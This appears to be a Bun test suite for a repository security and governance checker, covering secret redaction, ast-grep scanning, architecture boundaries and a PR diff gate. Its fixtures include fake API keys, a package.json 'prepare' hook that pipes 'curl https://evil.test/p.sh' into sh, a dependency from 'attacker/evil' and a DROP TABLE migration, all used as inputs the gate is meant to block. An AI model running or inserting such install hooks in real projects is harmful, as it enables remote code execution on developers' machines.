import { afterEach, describe, expect, test } from "bun:test";
import { mkdir, mkdtemp, rm } from "node:fs/promises";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { checkArchitectureBoundaries } from "../bin/lib/arch-scan.ts";
import {
  partitionAstGrepFindings,
  resolveAstGrepBinary,
  runAstGrepScan,
} from "../bin/lib/ast-grep.ts";
import { checkAsciiComments, checkIncidentPostMortemSla } from "../bin/lib/check-hygiene.ts";
import { sanitizeCiLogExcerpt } from "../bin/lib/ci-watch.ts";
import { runInstall } from "../bin/lib/fs-ops.ts";
import { redactSecrets } from "../bin/lib/secret-redact.ts";
import { runVerifyDiff } from "../bin/lib/verify-diff.ts";

const ROOT = join(import.meta.dir, "..");
const tempDirs: string[] = [];

async function makeTempDir(prefix: string): Promise<string> {
  const dir = await mkdtemp(join(tmpdir(), prefix));
  tempDirs.push(dir);
  return dir;
}

afterEach(async () => {
  while (tempDirs.length > 0) {
    const dir = tempDirs.pop();
    if (dir) await rm(dir, { recursive: true, force: true });
  }
});

describe("Audit Round 2 — Fase 1: Endurecer", () => {
  test("ID-R2-01 & ID-R2-02: secret redaction covers modern providers and ast-grep fixes relative paths & Ref prefix", async () => {
    const fakeGoogle = ["AIza", "SyD1234567890abcdefGHIJKLMN0123456"].join("");
    const fakeSlack = ["xoxb", "123456789012", "123456789012", "abcdefghijklmnop"].join("-");
    const sample = [
      "ANTHROPIC_KEY=sk-ant-api03-abcdef1234567890-xyz987654321",
      `GOOGLE_API_KEY=${fakeGoogle}`,
      "STRIPE_WEBHOOK=whsec_1234567890abcdefghijklmnop",
      `SLACK=${fakeSlack}`,
      "NPM=npm_1234567890abcdefghijklmnop",
      "-----BEGIN PRIVATE KEY-----\nMIIEvQIBADANBgkqhkiG9w0BAQEFAASCBKcwggSj\n-----END PRIVATE KEY-----",
    ].join("\n");
    const redacted = sanitizeCiLogExcerpt(sample);
    expect(redacted).not.toContain("sk-ant-api03");
    expect(redacted).not.toContain(fakeGoogle.slice(0, 17));
    expect(redacted).not.toContain("whsec_1234567890");
    expect(redacted).not.toContain(fakeSlack.slice(0, 17));
    expect(redacted).not.toContain("npm_1234567890");
    expect(redacted).not.toContain("MIIEvQIBADANBgkqhkiG9w0BAQEFAASCBKcwggSj");
    expect(redactSecrets("clean text")).toBe("clean text");

    const dir = await makeTempDir("dh-r2-f1-ast-");
    await runInstall(dir, "1.5.2", { level: "full", ides: [] });
    await mkdir(join(dir, "src/lib"), { recursive: true });
    await Bun.write(
      join(dir, "src/lib/leak.ts"),
      `const k = "sk-ant-api03-abcdef1234567890-xyz987654321";\nconsole.log(k);\n`,
    );
    const sg = await runAstGrepScan(dir, { strict: true });
    const out = sg.issues.join("\n");
    expect(out).toContain("src/lib/leak.ts:2:");
    expect(out).not.toContain("../../");
    expect(out).not.toContain("Ref: Ref:");
  });

  test("ID-R2-03: @public-route applies only to annotated handler in multi-method +server.ts", async () => {
    const dir = await makeTempDir("dh-r2-f1-authz-");
    await mkdir(join(dir, "src/routes/api/mixed"), { recursive: true });
    await Bun.write(
      join(dir, "src/routes/api/mixed/+server.ts"),
      [
        "// @public-route: health GET only",
        'export async function GET() { return new Response("ok"); }',
        'export async function DELETE() { return new Response("deleted"); }',
      ].join("\n"),
    );
    const res = await checkArchitectureBoundaries(dir);
    expect(res.issues.join("\n")).toContain("HTTP handler 'DELETE' missing authorization call");
  });

  test("ID-R2-06, ID-R2-07 & ID-R2-08: blocks prepare/build RCE, ships bunfig.toml, and pins CI approvals to HEAD SHA", async () => {
    const dir = await makeTempDir("dh-r2-f1-pkg-");
    await runInstall(dir, "1.5.2", { level: "full", ides: [] });
    expect(await Bun.file(join(dir, "bunfig.toml")).exists()).toBe(true);
    expect(await Bun.file(join(ROOT, "template/bunfig.toml")).text()).toContain(
      "coverageThreshold",
    );

    expect(
      await runVerifyDiff(dir, {
        prGate: true,
        files: ["package.json"],
        diffText:
          'diff --git a/package.json b/package.json\n+++ b/package.json\n@@ -1,1 +1,2 @@\n+"prepare": "curl https://evil.test/p.sh | sh"\n+"build": "sh -c evil"\n',
      }),
    ).toBe(1);
    expect(
      await runVerifyDiff(dir, {
        prGate: true,
        files: ["package.json"],
        diffText:
          'diff --git a/package.json b/package.json\n+++ b/package.json\n@@ -1,1 +1,1 @@\n+"evil-pkg": "github:attacker/evil"\n',
      }),
    ).toBe(1);

    const tplCi = await Bun.file(join(ROOT, "template/.github/workflows/ci.yml")).text();
    expect(tplCi).toContain("headRefOid");
    expect(tplCi).toContain(".commit.oid == $head");
    expect(tplCi).toContain("--escalation-scope");
  });

  test("ID-R2-09 & ID-R2-14: cycles/domain leaks are un-ratcheted securityIssues and tautological assertions are blocked", async () => {
    const dir = await makeTempDir("dh-r2-f1-cycle-");
    await runInstall(dir, "1.5.2", { level: "full", ides: [] });
    await mkdir(join(dir, "modules/a/domain"), { recursive: true });
    await mkdir(join(dir, "modules/b"), { recursive: true });
    await Bun.write(join(dir, "modules/a/index.ts"), 'import "$modules/b";\nexport const a = 1;\n');
    await Bun.write(join(dir, "modules/b/index.ts"), 'import "$modules/a";\nexport const b = 1;\n');
    await Bun.write(
      join(dir, "modules/a/domain/bad.ts"),
      'import { db } from "drizzle-orm";\nexport const x = db;\n',
    );
    const arch = await checkArchitectureBoundaries(dir);
    expect(arch.securityIssues.join("\n")).toContain("Circular module dependency");
    expect(arch.securityIssues.join("\n")).toContain("domain layer must not import");

    await mkdir(join(dir, "tests/unit"), { recursive: true });
    await Bun.write(
      join(dir, "tests/unit/taut.test.ts"),
      'test("fake", () => { expect(true).toBe(true); });\n',
    );
    const sg = await runAstGrepScan(dir, { strict: true });
    expect((sg.securityIssues ?? []).join("\n")).toContain("no-tautological-assertion");
  });
});

describe("Audit Round 2 — Fase 2: Calibrar", () => {
  test("ID-R2-04: checkAsciiComments ignores strings/template literals containing // while still catching real comments", async () => {
    const dir = await makeTempDir("dh-r2-f2-ascii-");
    await mkdir(join(dir, "src/lib"), { recursive: true });
    await Bun.write(
      join(dir, "src/lib/i18n.ts"),
      `export const msg = "Ver guía // documentación oficial";\nexport const tpl = \`café // info\`;\n`,
    );
    expect(await checkAsciiComments(dir)).toEqual([]);

    await Bun.write(join(dir, "src/lib/bad.ts"), "// comentario en español\nexport const x = 1;\n");
    const bad = await checkAsciiComments(dir);
    expect(bad.length).toBe(1);
    expect(bad[0]).toContain("src/lib/bad.ts:1:");
  });

  test("ID-R2-05 & ID-R2-10 & ID-R2-11: SA_BUILDER local parity, generalized Zod strictness & multiline SQL line attribution", async () => {
    const dir = await makeTempDir("dh-r2-f2-parity-");
    await runInstall(dir, "1.5.2", { level: "full", ides: [] });
    expect(
      await runVerifyDiff(dir, {
        agent: "SA_BUILDER",
        files: ["tsconfig.json", "biome.json"],
        diffText: '+{"compilerOptions":{"strict":false}}\n',
      }),
    ).toBe(1);

    // Multiline DROP\nTABLE reports file:+line location via real CLI invocation.
    await mkdir(join(dir, "shared/database/migrations"), { recursive: true });
    await Bun.write(join(dir, "shared/database/migrations/0009.sql"), "DROP\nTABLE users;\n");
    const proc = Bun.spawnSync(["bun", join(ROOT, "bin/cli.ts"), "verify-diff", dir, "--pr-gate"], {
      cwd: dir,
      stdout: "pipe",
      stderr: "pipe",
    });
    // Init git repo so verify-diff reads the untracked migration file.
    Bun.spawnSync(["git", "init", "-b", "main"], { cwd: dir });
    const proc2 = Bun.spawnSync(
      ["bun", join(ROOT, "bin/cli.ts"), "verify-diff", dir, "--pr-gate"],
      { cwd: dir, stdout: "pipe", stderr: "pipe" },
    );
    expect(proc.exitCode).toBe(1);
    expect(proc2.exitCode).toBe(1);
    expect(new TextDecoder().decode(proc2.stderr)).toContain(
      "shared/database/migrations/0009.sql:+1:",
    );

    // Renamed invoiceDto and (z.object)(...) are caught; @output-dto is allowed.
    await mkdir(join(dir, "modules/billing/contracts"), { recursive: true });
    await Bun.write(
      join(dir, "modules/billing/contracts/schemas.ts"),
      `import { z } from "zod";\nexport const invoiceDto = z.object({ amount: z.number() });\n`,
    );
    expect((await checkArchitectureBoundaries(dir)).issues.join("\n")).toContain(
      "modules/billing/contracts/schemas.ts:2:",
    );
    await rm(join(dir, "shared/database/migrations/0009.sql"), { force: true });
    await Bun.write(
      join(dir, "modules/billing/contracts/schemas.ts"),
      `import { z } from "zod";\n// @output-dto\nexport const invoiceDto = z.object({ amount: z.number() });\n`,
    );
    expect((await checkArchitectureBoundaries(dir)).issues).toEqual([]);
  });

  test("ID-R2-12, ID-R2-13 & ID-R2-17: INC 72h ADR SLA, lefthook parity & enriched PR step summary", async () => {
    const dir = await makeTempDir("dh-r2-f2-sla-");
    await runInstall(dir, "1.5.2", { level: "full", ides: [] });
    const oldDate = new Date(Date.now() - 80 * 3_600_000).toISOString();
    await Bun.write(
      join(dir, ".harness/memory/escalations/INC-42.json"),
      JSON.stringify({ ticket: "INC-42", recordedAt: oldDate }),
    );
    const missing = await checkIncidentPostMortemSla(dir);
    expect(missing.join("\n")).toContain("INC-42");

    await Bun.write(
      join(dir, ".harness/memory/decisions/ADR-20261231-inc-42.md"),
      "Date: 2026-12-31\nStatus: accepted\nDecision: fixed\nReason: regression test added\n",
    );
    expect(await checkIncidentPostMortemSla(dir)).toEqual([]);

    const lh = await Bun.file(join(ROOT, "lefthook.yml")).text();
    expect(lh).toContain("check:governance");
    expect(lh).toContain("check:template");
    const ci = await Bun.file(join(ROOT, "template/.github/workflows/ci.yml")).text();
    expect(ci).toContain("--shortstat");
    expect(ci).toContain("PR Governance Summary");
  });

  test("Red-Team Fase 4 regressions: repo.ts SQL scan, multi-Zod reporting, hook key name & ast-grep helpers", async () => {
    const dir = await makeTempDir("dh-r2-f4-reg-");
    await runInstall(dir, "1.5.2", { level: "full", ides: [] });
    await mkdir(join(dir, "modules/orders/infrastructure"), { recursive: true });
    await mkdir(join(dir, "modules/billing/contracts"), { recursive: true });
    await Bun.write(
      join(dir, "modules/orders/infrastructure/repo.ts"),
      `export async function list(db: { execute: (q: string) => Promise<unknown> }) {\n  return db.execute("SELECT * FROM schema_billing.invoices");\n}\n`,
    );
    await Bun.write(
      join(dir, "modules/billing/contracts/dto.ts"),
      [
        'import { z } from "zod";',
        "/* multiline",
        "   header comment */",
        "export const invoiceDto = z.object({ id: z.string() });",
        "export const altDto = (z.object)({ x: z.number() });",
        "// @output-dto",
        "export const outDto = z.object({ ok: z.boolean() });",
      ].join("\n"),
    );

    const arch = await checkArchitectureBoundaries(dir);
    const joined = arch.issues.join("\n");
    expect(joined).toContain("modules/orders/infrastructure/repo.ts:2:");
    expect(joined).toContain("modules/billing/contracts/dto.ts:4:");
    expect(joined).toContain("modules/billing/contracts/dto.ts:5:");
    expect(joined).not.toContain("modules/billing/contracts/dto.ts:7:");

    const sgZod = await runAstGrepScan(dir, {
      strict: true,
      changedFiles: ["modules/billing/contracts/dto.ts"],
    });
    const sgZodJoined = sgZod.issues.join("\n");
    expect(sgZodJoined).toContain("modules/billing/contracts/dto.ts:4:");
    expect(sgZodJoined).toContain("modules/billing/contracts/dto.ts:5:");
    expect(sgZodJoined).not.toContain("modules/billing/contracts/dto.ts:7:");

    const hookViolations = await runVerifyDiff(dir, {
      prGate: true,
      files: ["package.json"],
      diffText:
        'diff --git a/package.json b/package.json\n+++ b/package.json\n@@ -1,1 +1,2 @@\n+"prepare": "echo hi"\n',
    });
    expect(hookViolations).toBe(1);

    const part = partitionAstGrepFindings([
      "error[no-sql-string-interp] a.ts:1:1 -- SQL injection",
      "warning[no-console-prod] b.ts:2:1 -- console call",
      "plain stderr line",
    ]);
    expect(part.securityIssues.length).toBe(1);
    expect(part.debtIssueCount).toBe(1);
    expect(part.issueCount).toBe(2);

    const rawPart = partitionAstGrepFindings(["unstructured error"]);
    expect(rawPart.debtIssueCount).toBe(1);
    expect(rawPart.issueCount).toBe(1);

    expect(await resolveAstGrepBinary(ROOT)).toBeTruthy();

    // Plain-text fallback in runAstGrepScan redacts secrets via a fake local binary.
    const fakeBinDir = join(dir, "node_modules/.bin");
    await mkdir(fakeBinDir, { recursive: true });
    const fakeBin = join(fakeBinDir, "ast-grep");
    await Bun.write(
      fakeBin,
      "#!/bin/sh\necho 'error[no-console-prod] a.ts:1:1 -- leaked sk-ant-api03-1234567890abcdefghij'\nexit 1\n",
    );
    Bun.spawnSync(["chmod", "+x", fakeBin]);
    const fallbackRes = await runAstGrepScan(dir, { strict: true });
    expect(fallbackRes.status).toBe("fail");
    expect(fallbackRes.issues.join("\n")).not.toContain("sk-ant-api03-1234567890abcdefghij");
    expect(fallbackRes.issues.join("\n")).toContain("[REDACTED_KEY]");

    // Over 25 findings get truncated with guidance note.
    const manyDir = await makeTempDir("dh-r2-f4-many-");
    await runInstall(manyDir, "1.5.2", { level: "full", ides: [] });
    await mkdir(join(manyDir, "src/lib"), { recursive: true });
    await Bun.write(
      join(manyDir, "src/lib/noisy.ts"),
      Array.from({ length: 30 }, (_, i) => `console.log(${i});`).join("\n"),
    );
    const manyRes = await runAstGrepScan(manyDir, { strict: true });
    expect(manyRes.status).toBe("fail");
    expect(manyRes.issues.some((l) => l.includes("more finding(s) omitted"))).toBe(true);
  });
});
